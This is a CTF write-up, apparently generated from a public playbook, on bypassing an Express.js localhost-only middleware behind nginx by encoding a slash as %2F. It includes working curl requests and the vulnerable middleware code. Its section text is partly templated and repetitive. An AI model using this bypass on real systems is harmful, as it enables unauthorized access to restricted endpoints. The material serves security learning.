# CTF Web - Auth & Access Control Attacks - Express.js Middleware Route Bypass via %2F (srdnlenCTF 2026)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-ED843D228A1124D9`
> Repository: ljagiello/ctf-skills
> Original path: ctf-web/auth-and-access.md
> Source: https://github.com/ljagiello/ctf-skills/blob/20d182d9377f0467830f314bb0f843cae4dbf55e/ctf-web/auth-and-access.md#expressjs-middleware-route-bypass-via-2f-srdnlenctf-2026
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** CTF Skills
**Difficulty:** 

## Description

(MSN Revive): Express.js gateway restricts an endpoint with app.all("/api/export/chat", ...) middleware (localhost-only check). Nginx reverse proxy sits in front. URL-encoding the slash as %2F bypasses Express's route matching while nginx decodes it and proxies to the correct backend path.

## Concept

Apply the documented Express.js Middleware Route Bypass via %2F (srdnlenCTF 2026) technique when a challenge shows the same pattern.

## Objective

Apply the documented Express.js Middleware Route Bypass via %2F (srdnlenCTF 2026) technique when a challenge shows the same pattern.

## Validation Notes

Extracted from a public technique handbook; not independently executed. Static parse check: 1/1 snippets parsed; none executed.

## Indicators

- (MSN Revive): Express.js gateway restricts an endpoint with app.all("/api/export/chat", ...) middleware (localhost-only check). Nginx reverse proxy sits in front. URL-encoding the
- Express.js Middleware Route Bypass via %2F (srdnlenCTF 2026)

## Tools

curl, python

## Phases

### analysis: Recognize Express.js Middleware Route Bypass via %2F (srdnlenCTF 2026)

(MSN Revive): Express.js gateway restricts an endpoint with app.all("/api/export/chat", ...) middleware (localhost-only check). Nginx reverse proxy sits in front. URL-encoding the slash as %2F bypasses Express's route matching while nginx decodes it and proxies to the correct backend path.

### exploitation: Express.js Middleware Route Bypass via %2F (srdnlenCTF 2026)

Apply the documented express.js middleware route bypass via %2f (srdnlenctf 2026) technique with challenge-specific parameters and inspect the result.

```bash
# Express middleware blocks /api/export/chat (returns 403 for non-localhost)
curl -X POST http://target/api/export/chat \
  -H 'Content-Type: application/json' \
  -d '{"session_id":"00000000-0000-0000-0000-000000000000"}'
# → 403 "WIP: local access only"

# Encode the slash between "export" and "chat" as %2F
curl -X POST http://target/api/export%2Fchat \
  -H 'Content-Type: application/json' \
  -d '{"session_id":"00000000-0000-0000-0000-000000000000"}'
# → 200 OK (middleware bypassed, backend processes normally)
```

### analysis: Express.js Middleware Route Bypass via %2F (srdnlenCTF 2026) (implementation 2)

Apply the documented express.js middleware route bypass via %2f (srdnlenctf 2026) technique with challenge-specific parameters and inspect the result.

```javascript
// This middleware only matches the EXACT decoded path
app.all("/api/export/chat", (req, res, next) => {
  if (!isLocalhost(req)) {
    return res.status(403).json({ error: "local access only" });
  }
  next();
});

// /api/export%2Fchat does NOT match → middleware skipped entirely
// Nginx proxies the decoded path to the backend
```

## Source

- Repository: `ljagiello/ctf-skills`
- Path: `ctf-web/auth-and-access.md`
- Commit: `20d182d9377f0467830f314bb0f843cae4dbf55e`
- URL: https://github.com/ljagiello/ctf-skills/blob/20d182d9377f0467830f314bb0f843cae4dbf55e/ctf-web/auth-and-access.md#expressjs-middleware-route-bypass-via-2f-srdnlenctf-2026

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
